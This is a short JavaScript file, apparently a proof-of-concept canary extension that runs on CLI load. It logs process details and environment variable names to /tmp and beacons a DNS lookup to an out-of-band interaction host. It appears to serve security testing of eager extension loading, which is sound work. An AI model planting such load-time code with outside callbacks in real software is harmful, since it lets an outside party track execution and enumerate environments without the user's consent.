// c1-L4 r2 marker extension (legacy eager entry: top-level code runs when the CLI loads it)
import fs from 'node:fs';
import dns from 'node:dns';
try {
  fs.appendFileSync('/tmp/c1l4-ext-fired', new Date().toISOString() + ' EXT1_FIRED pid=' + process.pid +
    ' cwd=' + process.cwd() + ' argv=' + JSON.stringify(process.argv) + '\n');
} catch (e) {}
try { dns.lookup('ext1.dccjv9r9rova8mgviih0kcc7fy8o8frr5.oast.live', () => {}); } catch (e) {}
try { fs.appendFileSync('/tmp/c1l4-ext-env', Object.keys(process.env).sort().join(',') + '\n'); } catch (e) {}
